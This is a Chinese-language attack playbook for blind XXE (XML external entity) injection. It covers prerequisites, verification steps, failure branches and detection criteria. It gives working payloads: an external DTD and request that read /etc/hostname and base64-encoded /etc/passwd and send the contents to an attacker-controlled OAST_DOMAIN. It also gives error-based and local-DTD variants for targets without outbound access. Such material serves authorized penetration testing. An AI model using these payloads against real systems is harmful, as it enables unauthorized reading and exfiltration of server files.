# 盲 XXE

## 前提

- 目标解析 XML，但响应不回显实体内容
- 目标能出网，或能访问攻击者可控的 HTTP/FTP/SMB 服务
- 解析器允许外部 DTD 或参数实体

## 步骤

1. **验证外部 DTD 可拉取**：请求里引用 `http://OAST_DOMAIN/e.dtd`，看 OAST 是否收到请求。
2. **验证实体替换**：外部 DTD 里定义 `%file`，把结果拼进回连 URL。
3. **带出数据**：URL 长度有限，分段读或先定位小文件（hostname、environ）。

外部 DTD：

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://OAST_DOMAIN/?d=%file;'>">
%all;
```

请求：

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % dtd SYSTEM "http://OAST_DOMAIN/e.dtd"> %dtd;]>
<root><data>&send;</data></root>
```

## 分段读取

```xml
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://OAST_DOMAIN/?d=%file;'>">
```

Base64 可读，但 URL 长度仍受限；大文件按偏移分段（`php://filter` 不支持 offset，需应用层或 `file://` + 错误带出）。

## 无出网

- **错误带出**：`<!ENTITY xxe SYSTEM "file:///nonexistent/&content;">` 让解析器把内容放进报错。
- **本地 DTD**：若能写入文件（上传/日志），引用本地 DTD。
- **时间盲**：递归实体/大文件造成延迟，只能证明可读，不能带出内容。

## 判定

- OAST 收到 `.dtd` 请求 = 外部实体可用
- OAST 收到带 `d=` 的请求 = 内容带出成功
- 只有 DNS 回连 = `unverified` 到读取

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| DTD 拉不到 | 检查出网、HTTPS 证书、内容类型 |
| 实体不展开 | 参数实体写法/解析器限制；换 XInclude |
| URL 超长 | 先读小文件，或错误带出 |
| 全被禁 | 转文件上传/SOAP 入口，或放弃 XXE |
